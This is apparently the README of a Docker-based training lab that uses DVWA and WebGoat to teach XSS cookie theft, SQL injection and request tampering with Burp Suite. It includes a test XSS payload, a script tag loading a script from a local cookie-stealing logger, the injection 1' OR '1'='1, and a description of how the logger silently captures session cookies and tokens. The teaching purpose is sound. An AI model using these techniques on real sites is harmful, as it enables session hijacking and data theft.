# Web Application Security — Lab Environment

> **Educational use only.**

Cybersecurity lab for learning:
  - Cross-Site Scripting (XSS), 
  - SQL Injection,
  - HTTP request interception, and session hijacking. 

This project uses Docker to run industry-standard practice targets: **DVWA** and **WebGoat**.

---

## What You Will Learn

By completing this lab you will be able to:

- **Explain XSS** — Demonstrate cookie theft via reflected and stored XSS payloads
- **Execute SQL Injection** — Extract sensitive data from a database
- **Intercept HTTP traffic** — Use Burp Suite or OWASP ZAP to modify requests
- **Understand session hijacking** — Why the `HttpOnly` flag and input validation matter
- **Use DVWA & WebGoat** — Industry-standard vulnerable applications for security training

---

## Prerequisites

| Requirement | Notes |
|---|---|
| **Basic HTML/JavaScript** | Need to know what a `<script>` tag is |
| **Basic HTTP knowledge** | GET/POST, headers, cookies |
| **Docker Desktop** | [macOS/Windows](https://www.docker.com/products/docker-desktop/) · Linux: `sudo apt install docker.io docker-compose-plugin` |
| **Node.js v22+** | For the cookie logger (`node --version`) |
| **Firefox** (recommended) | Chrome blocks some XSS payloads with its built-in XSS auditor |

**No prior security experience required.** If you don't know what HTTP cookies are, you'll learn in Exercise 1.

### Installing Docker and Node.js (first-time setup)

If you have never installed Docker or Node.js, install them **before** starting the lab. Check that they work by running `docker --version` and `node --version` (Node.js v22 or higher required).

- **Docker:** [Install Docker](https://docs.docker.com/get-docker/) — official install guide for all platforms. [Docker troubleshooting](https://docs.docker.com/desktop/troubleshoot/overview/).
- **Node.js:** [Install Node.js](https://nodejs.org/en/download/) — official downloads and install instructions. [Troubleshooting Node.js](https://nodejs.org/en/docs/guides/troubleshooting/).

When both commands succeed, continue with [Step 1: Start the Lab Containers](#step-1-start-the-lab-containers).

---

## Running in a Virtual Machine (VM)

If you use a VM for this lab (e.g. course environment, isolated testing):

- **Run everything inside one VM** — Docker, Node.js, browser, and Burp Suite (or ZAP) all on the same VM. Then all URLs (`localhost:4280`, `localhost:8000`, `127.0.0.1:8080`) work without changes.
- **VM resources:** Allocate at least **4 GB RAM**, **2 CPU cores**, and **20 GB disk** so Docker (DVWA + WebGoat + MariaDB) and the proxy run smoothly.
- **Snapshots:** Take a VM snapshot after installing Docker and Node.js (before `docker compose up`). You can reset to that state if something breaks or for a clean rerun.
- **If you split host and VM:** For example, Docker on the host and browser in the VM (or the opposite), replace `localhost` in the README with the IP of the machine where each service runs (e.g. the host’s IP from the VM, or the VM’s IP from the host). You may need to allow the proxy and cookie logger ports (8080, 8000) through the VM network/firewall.

---

## Lab Architecture

```
Your Browser (Firefox + Burp Suite proxy)
        │
        ├─────► DVWA (http://localhost:4280)
        │       Intentionally vulnerable PHP app
        │       Username: admin / Password: password
        │
        ├─────► WebGoat (http://localhost:8090/WebGoat)
        │       Interactive security lessons
        │
        └─────► Cookie Logger (http://localhost:8000)
                Listens for stolen cookies
                (started with: node cookie_logger.js)

Your Machine (Burp Suite proxy intercepts traffic)
        ↕ (modify requests before sending)
        Port 127.0.0.1:8080
```

---

## Step 1: Start the Lab Containers

First, verify Docker is installed:

```bash
docker --version
# Expected output: Docker version 24.0.0 or later
```

Then start all services:

```bash
docker compose up -d
```

Wait 1–2 minutes. To check if services are ready:

```bash
docker compose logs
```

### Services

| Service | URL | Credentials |
|---|---|---|
| **DVWA** | http://localhost:4280 | `admin` / `password` |
| **WebGoat** | http://localhost:8090/WebGoat | Register on first visit |

### Initialize DVWA Database (First Time Only)

1. Go to http://localhost:4280 → you'll see a setup page
2. Click **Create / Reset Database** at the bottom
3. Wait for confirmation, then log in with `admin` / `password`
4. Click **DVWA Security** (left sidebar) → Set level to **Low** → Submit

---

## Step 2: Install a Web Proxy (Burp Suite or ZAP)

A proxy tool lets you see and modify every HTTP request. This is **essential** for Exercise 4.

### Option A: Burp Suite Community (Recommended)

1. Download: https://portswigger.net/burp/communitydownload
2. Launch Burp → **Proxy** tab → confirm it listens on `127.0.0.1:8080`
3. Configure your browser to use this proxy (see table below)
4. Visit http://burp → download the CA certificate
5. Import the certificate in your browser:
   - **Firefox:** Settings → Privacy & Security → Certificates → View Certificates → Import → select file → check "Trust this CA"
   - **Chrome:** Settings → Security → Manage Certificates → Import → select file

This lets Burp decrypt HTTPS traffic.

### Option B: OWASP ZAP

Download: https://www.zaproxy.org/download/ → default proxy is `127.0.0.1:8080`

### Browser Proxy Configuration

| Browser | Steps |
|---|---|
| **Firefox** | Settings → Network Settings → Manual proxy configuration → HTTP Proxy: `127.0.0.1`, Port: `8080` |
| **Chrome** | Settings → System → Proxy settings (opens OS proxy panel) |
| **Any browser** | Install **FoxyProxy** extension for easy on/off switching |

**Firefox and localhost:** Firefox never proxies `localhost` or `127.0.0.1` — this is built-in and cannot be changed. For Exercise 4, use your machine's IP instead of localhost (e.g. `http://192.168.1.100:4280`). Find your IP: `ipconfig getifaddr en0` (macOS) or `hostname -I` (Linux).

---

## Step 3: Start the Cookie Logger

Open a **new terminal** and keep this running:

```bash
node cookie_logger.js
```

You should see:

```
Auth data logger running on http://localhost:8000
Waiting for cookies, tokens, or auth data...
```

It accepts three query parameters:
- `?cookie=...` — session cookies
- `?token=...` — JWT or auth tokens  
- `?data=...` — arbitrary encoded data

Stolen data is printed to the terminal **and** saved to `stolen_auth_data.txt`.

---

## Lab Exercises

### Exercise 1: Reflected XSS — Cookie Theft

**Goal:** Inject a JavaScript payload and steal the session cookie.

**What is XSS?** Cross-Site Scripting happens when user-supplied input is rendered without sanitization. The browser executes injected scripts.

**Steps:**

1. Log in to DVWA at http://localhost:4280 with `admin` / `password`
2. Click **XSS (Reflected)** in the left sidebar
3. Type your name (e.g., "Alice") and submit
   - Notice your input appears in the URL: `http://localhost:4280/vulnerabilities/xss_r/?name=Alice`
4. Test if the page is vulnerable by pasting this into the "What's your name?" field:
   ```
   <script>alert('XSS')</script>
   ```
   You should see an alert box pop up ✓

5. **Your task:** Stay on this page and use the same "What's your name?" input as in step 4. Craft a payload that sends the session cookie to your cookie logger (http://localhost:8000).

6. **How to verify:** Check the terminal where `node cookie_logger.js` is running. If your script worked, you will see the received cookie (and it will be appended to `stolen_auth_data.txt`).

**What happened?** (to complete the exercise)
- In 1–2 sentences, describe what your payload did: what ran in the browser, and how the cookie reached your logger.

**Learn more** (additional tasks)
- Set DVWA Security Level to **Medium** and try your payload again. Does it still work? Why or why not?
- Click **View Source** on the exercise page. What filtering was added compared to Low level?

---

### Exercise 2: Stored XSS — Persistent Malicious Script

**Goal:** Save a malicious script in the database so it runs for **every visitor**.

**What's the difference from reflected XSS?**
- Reflected XSS: only fires when victim clicks your crafted link
- **Stored XSS:** saved in the database, fires for every user who views the page (much more dangerous)

**Steps:**

1. In DVWA, click **XSS (Stored)**
2. You see a guest book with **Name** and **Message** fields
3. **Your task:** Open `cookie_logger.js` and find the line:
   ```
   const STEAL_SCRIPT = `....YOUR_SCRIPT_HERE....`;
   ```
   Replace `....YOUR_SCRIPT_HERE....` with your JavaScript that reads the session cookie and sends it to the logger (same logic as Exercise 1, but now in the file). Restart the cookie logger. The logger serves your script at `/s`. In the **Message** field (50-character limit), use this short payload:
   ```html
   <script src="http://localhost:8000/s"></script>
   ```
   The cookie logger serves your script at `/s` that should steals the cookie.

4. Enter any name (e.g., `test`) and submit
5. **Reload the page** — the script fires again automatically
6. **How to verify:** Check your cookie logger — it should receives the cookie on every reload

**What happened?** (to complete the exercise)
- In 1–2 sentences, describe the difference from reflected XSS: when does the script run, and for whom?

**Learn more** (additional tasks)
- Open Developer Tools (F12) → **Network** tab → reload the page. Can you spot the request to `localhost:8000`?
- What information does the browser leak about the victim?
- Why is stored XSS more dangerous than reflected XSS in a public comments section?

---

### Exercise 3: SQL Injection — Extracting Database Data

**Goal:** Use SQL injection to dump all usernames and password hashes.

**What is SQL Injection?** When user input is concatenated directly into SQL queries, attackers can close the string early and inject their own SQL.

Vulnerable query:
```sql
SELECT * FROM users WHERE user_id = '<input>'
```

An attacker enters: `1' OR '1'='1` → becomes `SELECT * FROM users WHERE user_id = '1' OR '1'='1'` (always true, returns all rows)

**Steps:**

1. In DVWA, click **SQL Injection**
2. Enter `1` and submit — you see one user record ✓
3. **Your task:** Craft an input that makes the query return **all** user records instead of one.

4. **Your task:** Craft an input that extracts usernames and password hashes from the database.

**How to verify:** If step 3 works, all users appear. If step 4 works, you see usernames with their MD5-hashed passwords.

**What happened?** (to complete the exercise)
- In 1–2 sentences, describe how your injection worked and why it was possible. How would a developer prevent this?

**Learn more** (additional tasks)
- Copy one MD5 hash and search on [CrackStation](https://crackstation.net/). Can you recover the plaintext password?
- Why is plain hashing (without salt) not enough?

---

### Exercise 4: HTTP Request Interception with Burp Suite

**Goal:** Intercept a login request and modify it before the server receives it.

**Before starting:** Log out of DVWA or open a Private/Incognito window configured to use Burp.

**Steps:**

1. Confirm Burp is running and your browser is proxied to `127.0.0.1:8080`
2. In Burp, go to **Proxy → Intercept** → click **Intercept is on**
3. In your browser, visit DVWA and submit the login form with wrong credentials. **Firefox users:** Use your machine's IP instead of localhost (e.g. `http://192.168.1.100:4280`) — Firefox never proxies localhost.
   ```
   Username: admin
   Password: wrongpassword
   ```
4. Burp intercepts the login request. You see the POST with `username=admin&password=wrongpassword`.

5. **Your task:** Modify the intercepted request so the login succeeds, then send it to the server.

6. **How to verify:** You should be logged in to DVWA.

**What happened?** (to complete the exercise)
- In 1–2 sentences, describe what you changed and why it worked. Why is the browser not a security boundary?

**Learn more** (additional tasks)
- Browse DVWA with Intercept off
- Check Burp's **Proxy → HTTP history** tab
- How many requests did your browser make?
- Look at the cookies sent with each request — this is exactly what an attacker captures with XSS

---

### Exercise 5: WebGoat Guided Lessons (Optional)

WebGoat provides step-by-step lessons with hints and built-in answers.

1. Open http://localhost:8090/WebGoat → register an account
2. Go to **(A3) Cross-Site Scripting** in the left menu
3. Complete **lessons 2, 5, and 7** — each has hints if you get stuck
4. After XSS, try the **SQL Injection (intro)** module — it builds on Exercise 3
5. Explore other modules: **CSRF**, **JWT attacks**, **Insecure Deserialization**

---

## Understanding the Cookie Logger

When you run an XSS payload in the victim's browser, it makes a request like:

```
GET /?cookie=PHPSESSID%3Dabc123 HTTP/1.1
Host: localhost:8000
```

The `cookie_logger.js` script:
1. Receives the request
2. Extracts the stolen data
3. Prints it to the terminal
4. Appends it to `stolen_auth_data.txt`
5. Responds with a 1×1 transparent GIF (so no error is visible to the victim)

This is a classic technique — browsers load images silently, making the data theft invisible.

---

## Stopping the Lab

```bash
# Stop containers (keep data)
docker compose down

# Stop and delete database (resets DVWA to clean state)
docker compose down -v
```

---

## Deliverables

Prepare a report with:

1. **Screenshots** — each successful attack (alert box, dumped data, cookie logger output, Burp intercept)
2. **Captured cookies** — relevant lines from `stolen_auth_data.txt`
3. **"Explore further" answers** — 1–2 sentences each
4. **Reflection per exercise:**
   - What vulnerability was exploited?
   - Real-world impact?
   - How would a developer prevent it?

---

## Quick Reference

| Task | Command / URL |
|---|---|
| Start lab | `docker compose up -d` |
| View logs | `docker compose logs -f` |
| Stop lab | `docker compose down` |
| Reset DVWA | `docker compose down -v` |
| DVWA | http://localhost:4280 · `admin` / `password` |
| DVWA setup (first time) | http://localhost:4280/setup.php |
| WebGoat | http://localhost:8090/WebGoat |
| Start cookie logger | `node cookie_logger.js` |
| Cookie logger listens on | http://localhost:8000 |
| Burp proxy | `127.0.0.1:8080` |

---

## Troubleshooting

**Using a VM?**
- Run Docker, Node, browser, and Burp in the same VM so `localhost` works. See [Running in a Virtual Machine (VM)](#running-in-a-virtual-machine-vm).

**DVWA shows setup page or "database not found"**
- Expected on first launch
- Click **Create / Reset Database** at the bottom
- If "Could not connect to database": wait 30–60 seconds for MariaDB to start, then refresh

**WebGoat page never loads**
- WebGoat takes 2–3 minutes to start
- Check progress: `docker compose logs -f webgoat`

**Cookie logger shows nothing**
- Is the logger running? (`node cookie_logger.js` in another terminal)
- Use `http://localhost:8000` not `https`
- Is port 8000 blocked by firewall?

**Burp/ZAP not intercepting traffic**
- Browser proxy set to `127.0.0.1:8080`? 
- Burp: **Proxy → Intercept → Intercept is on**
- For HTTPS: install proxy CA certificate in browser

**Burp shows only GET requests, or no POST for login**
- **Firefox never proxies localhost** — it is built-in and cannot be disabled. Use your machine's IP instead: `http://<your-ip>:4280` (e.g. `http://192.168.1.100:4280`). Find your IP: `ipconfig getifaddr en0` (macOS) or `hostname -I` (Linux).
- Firefox sends requests to `detectportal.firefox.com` when the proxy is on. Click **Forward** on those until the POST appears.
- Ensure you submit the login form *after* turning Intercept on.

**Page loads forever when using IP**
- Turn **Intercept off** first, load the page, then turn Intercept on and submit the login form. (Intercept holds requests — if it's on when the page loads, the browser waits indefinitely.)
- Or use **Proxy → HTTP history**: load the page and submit the form with Intercept off, then find the POST in HTTP history, right-click → Send to Repeater, modify the password, and send.

**XSS alert box doesn't appear**
- DVWA Security Level set to **Low**?
- Use **Firefox** (Chrome has built-in XSS auditor that blocks reflected payloads)
- Check Developer Tools (F12) → Console for blocked scripts

## Further Learning

- [OWASP Top Ten](https://owasp.org/Top10/) — 10 most critical web security risks (2025 release)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security) — free hands-on labs (no install required)
- [DVWA Documentation](https://github.com/digininja/DVWA)
- [WebGoat Documentation](https://github.com/WebGoat/WebGoat)
- [Burp Suite Getting Started](https://portswigger.net/burp/documentation/desktop/getting-started)
- [OWASP: A05:2025 Injection](https://owasp.org/Top10/2025/A05_2025-Injection/)
- [CWE-79: Improper Neutralization of Input During Web Page Generation (XSS)](https://cwe.mitre.org/data/definitions/79.html)

---

## License

MIT License — See LICENSE file for details.

This project is for **educational purposes only**. All vulnerable applications (DVWA, WebGoat) are for practice on your own machine or authorized test environments.

---